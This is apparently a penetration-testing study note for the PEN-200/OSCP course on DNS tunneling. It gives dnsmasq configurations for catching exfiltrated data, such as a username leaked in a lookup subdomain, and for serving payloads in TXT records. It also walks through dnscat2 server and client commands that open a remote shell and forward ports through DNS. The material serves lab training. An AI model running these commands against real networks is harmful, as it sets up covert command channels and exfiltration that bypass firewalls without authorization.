# DNS Tunneling

## When

The pivot can only send DNS out — every other protocol is filtered — and you need to move data or reach an internal service.

## Goal

Carry a command channel or a TCP tunnel inside DNS queries, so traffic passes a firewall that allows only port 53.

## How it works

DNS is almost never blocked, because without it nothing resolves. A tunnel encodes data in the **subdomain** of a query (exfiltration) and receives answers in the **record** (infiltration).

```text
client  →  <encoded-data>.yourdomain.com  →  your authoritative DNS server
        ←  TXT / CNAME / MX answer         ←
```

> Two requirements, and they decide whether the technique works at all:
> 1. **You control an authoritative DNS server** for a domain, or
> 2. the client can reach your IP **directly** on UDP/53 (`--dns server=`).

> Without one of the two, dnscat2 cannot connect. On an exam network you usually have neither: check before planning around DNS.

## Exfiltrate with dnsmasq

A quick way to prove DNS egress works and to capture what the target resolves.

```shell
cat dnsmasq.conf
```

```text
# Do not read /etc/resolv.conf or /etc/hosts
no-resolv
no-hosts

# Define the zone
auth-zone=feline.corp
auth-server=feline.corp
```

```shell
sudo dnsmasq -C dnsmasq.conf -d
```

> `-d` keeps it in the foreground so you see the queries. `-C` points at the config.

```shell
sudo tcpdump -i <interface> udp port 53
```

> Watch the queries arrive. Every lookup the target makes is visible, including the subdomain — which is where you hide data.

**On the internal host:**

```shell
resolvectl status
nslookup <domain>
```

> `resolvectl status` shows which DNS server the host uses. If it points at your dnsmasq, the target's queries reach you.

```shell
nslookup $(whoami).feline.corp
```

> The classic exfiltration proof: the username appears as a subdomain in your `tcpdump`. Encode binary data as Base64 or hex and split it across several queries.

## Infiltrate with TXT records

Serve data **back** to the target through DNS answers.

```shell
cat dnsmasq_txt.conf
```

```text
no-resolv
no-hosts

auth-zone=feline.corp
auth-server=feline.corp

txt-record=www.feline.corp,here's something useful!
txt-record=www.feline.corp,here's something else less useful.
```

```shell
sudo dnsmasq -C dnsmasq_txt.conf -d
```

**On the target:**

```shell
nslookup -type=txt www.feline.corp
```

> Both TXT records come back. Binary payloads can be served as Base64 or ASCII hex across several records.

## dnscat2

A full command-and-control channel over DNS: encrypted, with a shell and port forwarding.

> **In scope**: PEN-200 covers this as *Tunneling Through Deep Packet Inspection — DNS Tunneling with dnscat2*.

### Install

```shell
sudo apt install dnscat2
```

> The metapackage pulls in `dnscat2-server` (Ruby, runs on Kali) and `dnscat2-client` (C, runs on the target). The binaries are `dnscat2-server` and `dnscat`.

### Server — on Kali

```shell
dnscat2-server <domain>
```

> Listens on UDP/53 and waits for clients for `<domain>`. Needs root for port 53.

```shell
sudo dnscat2-server --dns 'host=0.0.0.0,port=53531,domain=feline.corp'
```

> Non-standard port, useful when 53 is taken or when you tunnel through another host.

```shell
sudo dnscat2-server --dns 'host=0.0.0.0,port=53' --security=open
```

> `--security=open` accepts unencrypted clients. Needed only if the client runs `--no-encryption`; by default both sides encrypt.

### Client — on the target

```shell
./dnscat <domain>
```

> Resolves `<domain>` through the target's configured DNS server, which forwards to your authoritative server.

```shell
./dnscat --dns server=<kali-ip>,port=53
```

> **Direct mode**: no authoritative domain needed. The client talks straight to your IP on UDP/53. This is the practical path on a lab network — but it is also the one firewalls block most often.

```shell
./dnscat --dns domain=feline.corp,server=<kali-ip>,port=53
```

> Both at once: the domain is used for the query names, the server for where to send them.

```shell
./dnscat --ping <domain>
```

> Checks that the server answers, without opening a session. Do this before debugging anything else.

### Sessions

```shell
dnscat2> windows
```

```text
0 :: main [active]
  dns1 :: DNS Driver running on 0.0.0.0:53 domains = feline.corp [*]
  1 :: command session (ubuntu-64)
  2 :: sh (ubuntu-64) [*]
```

> `windows` lists every window. `sessions` is an alias. `[*]` marks a window with activity since you last looked.

```shell
dnscat2> window -i 1
```

> Interact with a window by number. `session -i 1` is the same command.

```shell
dnscat2> help
```

> Lists the commands. `?` is not a documented alias — use `help`.

```shell
dnscat2> window --help
```

> Every command accepts `--help` (or `-h`) for its own syntax.

```shell
dnscat2> kill 2
```

> Ends a session. `ctrl-z` returns to the parent window without killing it.

### Shell

```shell
dnscat2> window -i 1
```

```text
command session (ubuntu-64) 1> shell
```

> The `shell` command must be run **inside a command session**, not from `main`. It spawns a new window with an interactive shell.

```shell
dnscat2> windows
```

```text
  2 :: sh (ubuntu-64) [*]
```

```shell
dnscat2> window -i 2
```

> Now you have a shell over DNS. Slow — every keystroke is a DNS query — but it works when nothing else does.

### Port forwarding

```shell
dnscat2> window -i 1
```

```text
command session (ubuntu-64) 1> listen 127.0.0.1:4455 10.10.10.20:445
```

> **`listen` runs inside a command session**, not from `main`. Syntax is the same as `ssh -L`:

```text
listen [lhost:]lport rhost:rport
```

> `lhost` defaults to `0.0.0.0`. The server listens on `lport` **on Kali**; every connection is forwarded through the client to `rhost:rport`, resolved **from the target**.

```shell
dnscat2> listen 0.0.0.0:4455 10.10.10.20:445
```

> Bind on all interfaces when another host must reach the tunnel. `127.0.0.1:4455` is enough when you connect from Kali.

```shell
smbclient -p 4455 -L //127.0.0.1/ -U <user> --password='<pass>'
```

> Connect to `127.0.0.1:<lport>` on **Kali**. `smbclient` uses `-p` for the port.

```shell
dnscat2> tunnels
```

> Lists the active tunnels.

## Common mistakes

```text
No authoritative DNS and no --dns server  → the client has nowhere to connect
`listen` from the main window             → must run inside a command session
`shell` from the main window              → same, it is a command-session command
`?` for help                              → use `help`
Port 53 without root                      → bind fails, use --dns port=53531
Client --no-encryption, server default    → rejected; add --security=open
Expecting speed                           → every packet is a DNS query, it is slow
Firewall blocks direct UDP/53             → direct mode fails; you need the authoritative path
Forgetting --ping                         → debug a session that never had a server
```

## Next

| Finding | Go to |
| --- | --- |
| Shell over DNS | enumerate the internal host |
| Port forwarded to Kali | connect to `127.0.0.1:<lport>` |
| DNS egress blocked | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling\|HTTP Tunneling]] — Chisel over HTTP |
| Need a full subnet | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |
| Need the DNS service itself | [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/53 DNS/DNS\|DNS]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling|HTTP Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling|SSH Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]]

## References

- https://github.com/iagox86/dnscat2
- https://www.kali.org/tools/dnscat2/
- https://github.com/iagox86/dnscat2/blob/master/doc/authoritative_dns_setup.md
- https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html
